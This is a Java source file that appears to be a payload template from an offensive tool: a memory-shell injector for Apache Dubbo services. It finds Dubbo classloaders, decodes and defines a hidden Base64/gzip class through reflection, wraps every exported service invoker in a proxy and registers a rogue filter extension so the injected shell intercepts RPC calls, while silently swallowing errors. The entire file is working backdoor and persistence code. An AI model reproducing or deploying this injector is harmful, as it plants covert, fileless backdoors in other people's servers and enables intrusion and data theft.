package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collection;
import java.util.Collections;
import java.util.IdentityHashMap;
import java.util.Iterator;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class DubboFilterInjector implements InvocationHandler {

    private static final String[] PROTOCOL_CLASSES = new String[]{
            "org.apache.dubbo.rpc.protocol.dubbo.DubboProtocol",
            "org.apache.dubbo.rpc.protocol.injvm.InjvmProtocol",
            "org.apache.dubbo.rpc.protocol.tri.TripleProtocol",
            "com.alibaba.dubbo.rpc.protocol.dubbo.DubboProtocol",
            "com.alibaba.dubbo.rpc.protocol.injvm.InjvmProtocol"
    };

    private static final String[] INVOKER_INTERFACES = new String[]{
            "org.apache.dubbo.rpc.Invoker",
            "com.alibaba.dubbo.rpc.Invoker"
    };

    private static String msg = "";
    private static boolean ok = false;

    private Object shell;
    private Class<?> invokerInterface;
    private Method invokeMethod;
    private Object delegateInvoker;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public DubboFilterInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] dubbo filter ready" : "[-] no active dubbo exporter or extension loader found";
        } catch (Throwable t) {
            msg = "[-] dubbo filter inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    private DubboFilterInjector(Object shell, Class<?> invokerInterface, Method invokeMethod, Object delegateInvoker) {
        this.shell = shell;
        this.invokerInterface = invokerInterface;
        this.invokeMethod = invokeMethod;
        this.delegateInvoker = delegateInvoker;
    }

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        String name = method.getName();
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxy == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "DubboFilterProxy[" + getClassName() + "]";
        }
        if ("invoke".equals(name)) {
            if (args != null && args.length == 1 && delegateInvoker != null) {
                Object invocation = args[0];
                Object[] resultHolder = new Object[1];
                if (shell != null && shell.equals(new Object[]{"dubbo", delegateInvoker, invocation, resultHolder})
                        && resultHolder[0] != null) {
                    return resultHolder[0];
                }
                return forwardInvoke(method, delegateInvoker, args);
            }
            if (args != null && args.length == 2) {
                Object invoker = args[0];
                Object invocation = args[1];
                Object[] resultHolder = new Object[1];
                if (shell != null && shell.equals(new Object[]{"dubbo", invoker, invocation, resultHolder})
                        && resultHolder[0] != null) {
                    return resultHolder[0];
                }
                Method m = invoker.getClass().getMethod("invoke", new Class[]{method.getParameterTypes()[1]});
                return forwardInvoke(m, invoker, new Object[]{invocation});
            }
        }
        if (delegateInvoker != null) {
            return forwardInvoke(method, delegateInvoker, args);
        }
        return null;
    }

    private static Object forwardInvoke(Method method, Object target, Object[] args) throws Throwable {
        try {
            return method.invoke(target, args);
        } catch (InvocationTargetException e) {
            throw e.getTargetException();
        }
    }

    public boolean inject() throws Exception {
        ClassLoader cl = findDubboClassLoader();
        if (cl == null) {
            return false;
        }
        Object shellInstance = loadShell(cl);
        boolean wrappedAny = false;
        Set<Object> visited = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());

        List<Object> protocols = collectProtocols(cl);
        for (int i = 0; i < protocols.size(); i++) {
            Object protocol = protocols.get(i);
            if (protocol == null || !visited.add(protocol)) {
                continue;
            }
            wrappedAny |= wrapProtocolExporters(protocol, cl, shellInstance);
        }

        wrappedAny |= registerFilterExtension(cl, shellInstance);
        return wrappedAny;
    }

    private ClassLoader findDubboClassLoader() {
        ClassLoader ctx = Thread.currentThread().getContextClassLoader();
        if (hasDubboClasses(ctx)) {
            return ctx;
        }
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread t : threads) {
            if (t == null) continue;
            ClassLoader tcl = t.getContextClassLoader();
            if (hasDubboClasses(tcl)) {
                return tcl;
            }
            ClassLoader ccl = t.getClass().getClassLoader();
            if (hasDubboClasses(ccl)) {
                return ccl;
            }
        }
        ClassLoader self = getClass().getClassLoader();
        if (hasDubboClasses(self)) {
            return self;
        }
        return null;
    }

    private static boolean hasDubboClasses(ClassLoader cl) {
        if (cl == null) return false;
        for (int i = 0; i < INVOKER_INTERFACES.length; i++) {
            try {
                Class.forName(INVOKER_INTERFACES[i], false, cl);
                return true;
            } catch (Throwable ignored) {
            }
        }
        return false;
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod(
                    "defineClass", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE});
            defineClass.setAccessible(true);
            clazz = (Class<?>) defineClass.invoke(cl, new Object[]{raw, Integer.valueOf(0), Integer.valueOf(raw.length)});
        }
        return clazz.newInstance();
    }

    private List<Object> collectProtocols(ClassLoader cl) {
        List<Object> protocols = new ArrayList<Object>();
        for (int i = 0; i < PROTOCOL_CLASSES.length; i++) {
            try {
                Class<?> protoCls = Class.forName(PROTOCOL_CLASSES[i], false, cl);
                Method[] methods = protoCls.getDeclaredMethods();
                for (int m = 0; m < methods.length; m++) {
                    Method method = methods[m];
                    if (Modifier.isStatic(method.getModifiers()) && method.getParameterTypes().length == 0
                            && protoCls.isAssignableFrom(method.getReturnType())) {
                        method.setAccessible(true);
                        Object instance = method.invoke(null, new Object[0]);
                        if (instance != null) {
                            protocols.add(instance);
                        }
                    }
                }
            } catch (Throwable ignored) {
            }
        }

        collectFromExtensionLoaders(cl, protocols);
        return protocols;
    }

    private void collectFromExtensionLoaders(ClassLoader cl, List<Object> protocols) {
        String[] loaderNames = new String[]{
                "org.apache.dubbo.common.extension.ExtensionLoader",
                "com.alibaba.dubbo.common.extension.ExtensionLoader"
        };
        String[] protoIfaces = new String[]{
                "org.apache.dubbo.rpc.Protocol",
                "com.alibaba.dubbo.rpc.Protocol"
        };
        for (int i = 0; i < loaderNames.length; i++) {
            try {
                Class<?> loaderCls = Class.forName(loaderNames[i], false, cl);
                Class<?> protoIface = Class.forName(protoIfaces[i], false, cl);
                collectProtocolFromLoader(loaderCls, protoIface, protocols);
                collectFromAllScopeModels(cl, loaderCls, protoIface, protocols);
            } catch (Throwable ignored) {
            }
        }
    }

    private void collectProtocolFromLoader(Class<?> loaderCls, Class<?> protoIface, List<Object> protocols) {
        try {
            Method getLoader = loaderCls.getMethod("getExtensionLoader", new Class[]{Class.class});
            Object loader = getLoader.invoke(null, new Object[]{protoIface});
            extractProtocolsFromExtensionLoader(loader, protocols);
        } catch (Throwable ignored) {
        }
    }

    private void collectFromAllScopeModels(ClassLoader cl, Class<?> loaderCls, Class<?> protoIface, List<Object> protocols) {
        try {
            Class<?> fwCls = Class.forName("org.apache.dubbo.rpc.model.FrameworkModel", false, cl);
            Method getAll = fwCls.getMethod("getAllInstances", new Class[0]);
            Object fwList = getAll.invoke(null, new Object[0]);
            if (fwList instanceof Collection) {
                Iterator<?> it = ((Collection<?>) fwList).iterator();
                while (it.hasNext()) {
                    Object fw = it.next();
                    try {
                        Method getExt = fw.getClass().getMethod("getExtensionLoader", new Class[]{Class.class});
                        Object loader = getExt.invoke(fw, new Object[]{protoIface});
                        extractProtocolsFromExtensionLoader(loader, protocols);
                    } catch (Throwable ignored) {
                    }
                    try {
                        Method getApps = fw.getClass().getMethod("getApplicationModels", new Class[0]);
                        Object apps = getApps.invoke(fw, new Object[0]);
                        if (apps instanceof Collection) {
                            Iterator<?> ait = ((Collection<?>) apps).iterator();
                            while (ait.hasNext()) {
                                Object app = ait.next();
                                Method getExt = app.getClass().getMethod("getExtensionLoader", new Class[]{Class.class});
                                Object loader = getExt.invoke(app, new Object[]{protoIface});
                                extractProtocolsFromExtensionLoader(loader, protocols);
                            }
                        }
                    } catch (Throwable ignored) {
                    }
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private void extractProtocolsFromExtensionLoader(Object loader, List<Object> protocols) {
        if (loader == null) return;
        try {
            Object cached = getFieldValue(loader, "cachedInstances");
            if (cached instanceof Map) {
                Iterator<?> it = ((Map<?, ?>) cached).values().iterator();
                while (it.hasNext()) {
                    Object holder = it.next();
                    Object val = getFieldValue(holder, "value");
                    if (val != null) {
                        protocols.add(val);
                    }
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private boolean wrapProtocolExporters(Object protocol, ClassLoader cl, Object shellInstance) {
        boolean wrapped = false;
        Object exportersObj = getFieldValue(protocol, "exporterMap");
        Collection<?> exporters = null;
        if (exportersObj instanceof Map) {
            exporters = ((Map<?, ?>) exportersObj).values();
        } else {
            try {
                Method getExporters = protocol.getClass().getMethod("getExporters", new Class[0]);
                Object res = getExporters.invoke(protocol, new Object[0]);
                if (res instanceof Collection) {
                    exporters = (Collection<?>) res;
                }
            } catch (Throwable ignored) {
            }
        }
        if (exporters == null) {
            return false;
        }
        Iterator<?> it = exporters.iterator();
        while (it.hasNext()) {
            Object exporter = it.next();
            if (exporter == null) continue;
            if (wrapExporterInvoker(exporter, cl, shellInstance)) {
                wrapped = true;
            }
        }
        return wrapped;
    }

    private boolean wrapExporterInvoker(Object exporter, ClassLoader cl, Object shellInstance) {
        try {
            Field invokerField = findField(exporter.getClass(), "invoker");
            if (invokerField == null) {
                Object inner = getFieldValue(exporter, "exporter");
                if (inner != null && inner != exporter) {
                    return wrapExporterInvoker(inner, cl, shellInstance);
                }
                return false;
            }
            invokerField.setAccessible(true);
            Object currentInvoker = invokerField.get(exporter);
            if (currentInvoker == null) return false;
            if (Proxy.isProxyClass(currentInvoker.getClass())) {
                InvocationHandler ih = Proxy.getInvocationHandler(currentInvoker);
                if (ih instanceof DubboFilterInjector) {
                    return true;
                }
            }
            Class<?> invIface = resolveInvokerInterface(currentInvoker, cl);
            if (invIface == null) return false;
            Method invMethod = findInvokeMethod(invIface);
            DubboFilterInjector handler = new DubboFilterInjector(shellInstance, invIface, invMethod, currentInvoker);
            Object proxy = Proxy.newProxyInstance(cl, new Class[]{invIface}, handler);
            setFieldValue(exporter, invokerField, proxy);
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private boolean registerFilterExtension(ClassLoader cl, Object shellInstance) {
        String[] loaderNames = new String[]{
                "org.apache.dubbo.common.extension.ExtensionLoader",
                "com.alibaba.dubbo.common.extension.ExtensionLoader"
        };
        String[] filterIfaces = new String[]{
                "org.apache.dubbo.rpc.Filter",
                "com.alibaba.dubbo.rpc.Filter"
        };
        String extName = sanitizeFilterName(getUrlPattern());
        boolean registered = false;
        for (int i = 0; i < loaderNames.length; i++) {
            try {
                Class<?> loaderCls = Class.forName(loaderNames[i], false, cl);
                Class<?> filterIface = Class.forName(filterIfaces[i], false, cl);
                Method getLoader = loaderCls.getMethod("getExtensionLoader", new Class[]{Class.class});
                Object loader = getLoader.invoke(null, new Object[]{filterIface});
                if (loader != null && injectIntoExtensionLoader(loader, filterIface, cl, shellInstance, extName)) {
                    registered = true;
                }
                Class<?> fwCls = Class.forName("org.apache.dubbo.rpc.model.FrameworkModel", false, cl);
                Object fwList = fwCls.getMethod("getAllInstances", new Class[0]).invoke(null, new Object[0]);
                if (fwList instanceof Collection) {
                    Iterator<?> it = ((Collection<?>) fwList).iterator();
                    while (it.hasNext()) {
                        Object fw = it.next();
                        Object fwLoader = fw.getClass().getMethod("getExtensionLoader", new Class[]{Class.class})
                                .invoke(fw, new Object[]{filterIface});
                        if (fwLoader != null && injectIntoExtensionLoader(fwLoader, filterIface, cl, shellInstance, extName)) {
                            registered = true;
                        }
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return registered;
    }

    @SuppressWarnings({"unchecked", "rawtypes"})
    private boolean injectIntoExtensionLoader(Object loader, Class<?> filterIface, ClassLoader cl,
                                                Object shellInstance, String extName) {
        try {
            Object cachedInstances = getFieldValue(loader, "cachedInstances");
            if (!(cachedInstances instanceof Map)) return false;
            Map map = (Map) cachedInstances;
            Object holder = map.get(extName);
            if (holder == null) {
                Class<?> holderCls = Class.forName(
                        loader.getClass().getPackage().getName().replace("extension", "utils") + ".Holder", false, cl);
                holder = holderCls.newInstance();
                map.put(extName, holder);
            }
            Object filterProxy = Proxy.newProxyInstance(cl, new Class[]{filterIface},
                    new DubboFilterInjector(shellInstance, null, null, null));
            Method setMethod = holder.getClass().getMethod("set", new Class[]{Object.class});
            setMethod.invoke(holder, new Object[]{filterProxy});
            return true;
        } catch (Throwable ignored) {
            return false;
        }
    }

    private static String sanitizeFilterName(String raw) {
        if (raw == null || raw.length() == 0 || "/*".equals(raw) || "{{urlPattern}}".equals(raw)) {
            return "nooneFilter";
        }
        String s = raw.startsWith("/") ? raw.substring(1) : raw;
        return s.length() == 0 ? "nooneFilter" : s;
    }

    private static Class<?> resolveInvokerInterface(Object invoker, ClassLoader cl) {
        for (int i = 0; i < INVOKER_INTERFACES.length; i++) {
            try {
                Class<?> c = Class.forName(INVOKER_INTERFACES[i], false, cl);
                if (c.isInstance(invoker)) {
                    return c;
                }
            } catch (Throwable ignored) {
            }
        }
        return null;
    }

    private static Method findInvokeMethod(Class<?> invIface) {
        Method[] methods = invIface.getMethods();
        for (int i = 0; i < methods.length; i++) {
            if ("invoke".equals(methods[i].getName()) && methods[i].getParameterTypes().length == 1) {
                return methods[i];
            }
        }
        return null;
    }

    private static Field findField(Class<?> cls, String name) {
        while (cls != null && cls != Object.class) {
            try {
                return cls.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) return null;
        Field f = findField(target.getClass(), name);
        if (f == null) return null;
        try {
            f.setAccessible(true);
            return f.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void setFieldValue(Object target, Field f, Object val) throws Exception {
        f.setAccessible(true);
        if (Modifier.isFinal(f.getModifiers())) {
            try {
                Field mod = Field.class.getDeclaredField("modifiers");
                mod.setAccessible(true);
                mod.setInt(f, f.getModifiers() & ~Modifier.FINAL);
            } catch (Throwable ignored) {
            }
        }
        f.set(target, val);
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
